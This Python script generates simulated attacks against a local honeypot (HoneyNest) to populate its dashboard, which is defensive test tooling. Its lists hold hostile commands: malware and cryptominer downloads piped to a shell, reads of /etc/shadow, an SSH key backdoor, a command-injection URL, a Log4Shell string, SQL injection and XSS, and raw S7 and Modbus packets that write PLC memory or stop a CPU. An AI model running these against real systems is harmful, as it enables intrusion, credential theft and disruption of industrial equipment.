#!/usr/bin/env python3
"""Fire realistic (but harmless) attacks at local HoneyNest sensors so the dashboard has data.

Only ever point this at honeypots you run. It defaults to 127.0.0.1.

    cd sensors && uv run python ../scripts/simulate_attacks.py --rounds 3
    cd sensors && uv run python ../scripts/simulate_attacks.py --only http --rounds 10

The HTTP sensor records the X-Forwarded-For address when started with HN_TRUST_XFF=true (the
local compose profile does this) so simulated HTTP attacks appear to come from around the world.
SSH and ICS attacks necessarily come from your own address.
"""

from __future__ import annotations

import argparse
import asyncio
import random
import struct
import sys

import aiohttp

try:
    import asyncssh
except ImportError:  # pragma: no cover
    asyncssh = None

# Documentation / well-known public ranges, spread across countries for the map.
PUBLIC_IPS = [
    "45.95.147.12", "185.220.101.34", "103.152.118.7", "61.177.172.104", "218.92.0.112",
    "179.43.180.10", "5.188.62.140", "194.26.29.53", "141.98.11.60", "92.63.197.97",
    "222.186.42.7", "112.85.42.88", "200.6.188.10", "41.216.186.89", "190.181.22.5",
    "134.209.120.33", "167.94.138.47", "80.94.95.115", "156.236.72.20", "36.110.228.254",
]
USERS = ["root", "admin", "ubuntu", "pi", "test", "oracle", "user", "postgres", "git", "support"]
PASSWORDS = ["123456", "password", "admin", "root", "12345678", "qwerty", "toor", "raspberry",
             "111111", "P@ssw0rd", "changeme", "letmein", "admin123", "1q2w3e4r"]
SSH_PLAYBOOKS = [
    ["uname -a", "cat /proc/cpuinfo | grep name | wc -l", "free -m", "w"],
    ["cd /tmp || cd /var/run", "wget http://45.95.147.12/bins/mirai.x86 -O x86",
     "chmod +x x86; ./x86 ssh.root", "rm -rf x86"],
    ["cat /etc/passwd", "cat /etc/shadow", "ls -la /root", "cat /root/.bash_history"],
    ["echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC0 attacker@kali' >> ~/.ssh/authorized_keys",
     "chattr +i ~/.ssh/authorized_keys", "crontab -l"],
    ["curl -fsSL http://185.220.101.34/xmrig.sh | sh", "nproc", "ps aux | grep -v grep | grep xmrig"],
    ["history -c", "export HISTFILE=/dev/null", "iptables -F", "pkill -9 kworkerds"],
]
HTTP_PATHS = [
    "/", "/.env", "/.git/config", "/wp-login.php", "/wp-admin/", "/phpmyadmin/", "/admin",
    "/manager/html", "/actuator/env", "/server-status", "/cgi-bin/luci", "/boaform/admin/formLogin",
    "/HNAP1/", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/solr/admin/info/system",
    "/robots.txt", "/backup.zip", "/config.php.bak",
]
HTTP_PAYLOADS = [
    "/products?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--%20",
    "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E",
    "/download?file=../../../../etc/passwd",
    "/ping?host=127.0.0.1;wget%20http://45.95.147.12/x.sh%20-O-|sh",
    "/index.php?s=/Index/\\think\\app/invokefunction&function=call_user_func_array",
    "/?XDEBUG_SESSION_START=phpstorm",
]
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "sqlmap/1.7.11#stable (https://sqlmap.org)",
    "Mozlila/5.0 (Linux; Android 7.0)", "zgrab/0.x", "python-requests/2.31.0",
    "Go-http-client/1.1", "${jndi:ldap://45.95.147.12:1389/Exploit}",
    "<img src=x onerror=alert('xss-in-ua')>",  # must render as inert text in the dashboard
    "curl/8.4.0", "masscan/1.3",
]


async def ssh_attack(host: str, port: int, rng: random.Random) -> str:
    if asyncssh is None:
        return "ssh skipped (asyncssh missing)"
    user = rng.choice(USERS)
    attempts = rng.sample(PASSWORDS, k=rng.randint(2, 6))
    if rng.random() < 0.5:
        attempts.append("123456")  # often succeeds: root/123456 is in the honeypot's accept list
        user = "root"
    for pw in attempts:
        try:
            async with asyncssh.connect(host, port, username=user, password=pw, known_hosts=None,
                                        client_keys=None, preferred_auth="password",
                                        connect_timeout=5) as conn:
                for cmd in rng.choice(SSH_PLAYBOOKS):
                    await conn.run(cmd, check=False, timeout=5)
                return f"ssh {user}:{pw} -> shell"
        except (asyncssh.PermissionDenied, asyncssh.DisconnectError):
            continue
        except (OSError, asyncio.TimeoutError, asyncssh.Error) as exc:
            return f"ssh error: {exc}"
    return f"ssh {user}: {len(attempts)} failed logins"


async def http_attack(base: str, session: aiohttp.ClientSession, rng: random.Random) -> str:
    ip = rng.choice(PUBLIC_IPS)
    headers = {"User-Agent": rng.choice(USER_AGENTS), "X-Forwarded-For": ip}
    n = 0
    for path in rng.sample(HTTP_PATHS, k=rng.randint(3, 8)) + rng.sample(HTTP_PAYLOADS, k=2):
        try:
            async with session.get(base + path, headers=headers, allow_redirects=False) as r:
                await r.read()
                n += 1
        except aiohttp.ClientError:
            pass
    for _ in range(rng.randint(1, 5)):
        form = {"log": rng.choice(USERS), "pwd": rng.choice(PASSWORDS)}
        if rng.random() < 0.2:
            form["log"] = "<script>alert('stored-xss')</script>"
        try:
            async with session.post(base + "/wp-login.php", data=form, headers=headers) as r:
                await r.read()
                n += 1
        except aiohttp.ClientError:
            pass
    return f"http {ip}: {n} requests"


# ---------------------------------------------------------------- ICS (S7comm + Modbus/TCP)

def _tpkt(payload: bytes) -> bytes:
    return struct.pack(">BBH", 3, 0, len(payload) + 4) + payload


COTP_CR = bytes.fromhex("11e00000000100c0010ac1020100c2020102")
S7_SETUP = bytes.fromhex("02f080" "32010000000000080000f0000001000101e0")
S7_READ_DB1 = bytes.fromhex("02f080" "320100000001000e00000401120a10020004000184000000")
S7_WRITE_DB1 = bytes.fromhex(
    "02f080" "320100000002000e00080501120a1002000400018400000000040020deadbeef")
S7_CPU_STOP = bytes.fromhex("02f080" "3201000000030010000029000000000009505f50524f4752414d")


async def s7_attack(host: str, port: int, rng: random.Random) -> str:
    try:
        reader, writer = await asyncio.wait_for(asyncio.open_connection(host, port), 5)
    except (OSError, asyncio.TimeoutError) as exc:
        return f"s7 error: {exc}"
    sent = []
    try:
        steps = [("cotp", COTP_CR), ("setup", S7_SETUP), ("read", S7_READ_DB1)]
        if rng.random() < 0.6:
            steps.append(("write", S7_WRITE_DB1))
        if rng.random() < 0.4:
            steps.append(("STOP", S7_CPU_STOP))
        for name, pdu in steps:
            writer.write(_tpkt(pdu))
            await writer.drain()
            try:
                await asyncio.wait_for(reader.read(1024), 2)
            except asyncio.TimeoutError:
                pass
            sent.append(name)
    finally:
        writer.close()
    return "s7 " + ",".join(sent)


def _mbap(tid: int, unit: int, pdu: bytes) -> bytes:
    return struct.pack(">HHHB", tid, 0, len(pdu) + 1, unit) + pdu


async def modbus_attack(host: str, port: int, rng: random.Random) -> str:
    try:
        reader, writer = await asyncio.wait_for(asyncio.open_connection(host, port), 5)
    except (OSError, asyncio.TimeoutError) as exc:
        return f"modbus error: {exc}"
    ops = [
        ("read_coils", bytes([0x01]) + struct.pack(">HH", 0, 16)),
        ("read_holding", bytes([0x03]) + struct.pack(">HH", 0, 10)),
        ("device_id", bytes([0x2B, 0x0E, 0x01, 0x00])),
    ]
    if rng.random() < 0.6:
        ops.append(("write_register", bytes([0x06]) + struct.pack(">HH", 1, 9999)))
    if rng.random() < 0.4:
        ops.append(("write_coils", bytes([0x0F]) + struct.pack(">HHB", 0, 8, 1) + b"\xff"))
    done = []
    try:
        for tid, (name, pdu) in enumerate(ops, start=1):
            writer.write(_mbap(tid, 1, pdu))
            await writer.drain()
            try:
                await asyncio.wait_for(reader.read(512), 2)
            except asyncio.TimeoutError:
                pass
            done.append(name)
    finally:
        writer.close()
    return "modbus " + ",".join(done)


async def main() -> int:
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawTextHelpFormatter)
    p.add_argument("--target", default="127.0.0.1")
    p.add_argument("--ssh-port", type=int, default=2222)
    p.add_argument("--http-port", type=int, default=8080)
    p.add_argument("--s7-port", type=int, default=10102)
    p.add_argument("--modbus-port", type=int, default=5020)
    p.add_argument("--rounds", type=int, default=3)
    p.add_argument("--only", choices=["ssh", "http", "ics"], action="append")
    p.add_argument("--seed", type=int, default=None)
    args = p.parse_args()
    kinds = set(args.only or ["ssh", "http", "ics"])
    rng = random.Random(args.seed)  # noqa: S311 - simulation, not crypto
    base = f"http://{args.target}:{args.http_port}"
    async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=10)) as session:
        for r in range(args.rounds):
            tasks = []
            if "ssh" in kinds:
                tasks += [ssh_attack(args.target, args.ssh_port, rng) for _ in range(3)]
            if "http" in kinds:
                tasks += [http_attack(base, session, rng) for _ in range(5)]
            if "ics" in kinds:
                tasks += [s7_attack(args.target, args.s7_port, rng),
                          modbus_attack(args.target, args.modbus_port, rng)]
            for res in await asyncio.gather(*tasks, return_exceptions=True):
                print(f"[round {r + 1}] {res}")
    return 0


if __name__ == "__main__":
    sys.exit(asyncio.run(main()))
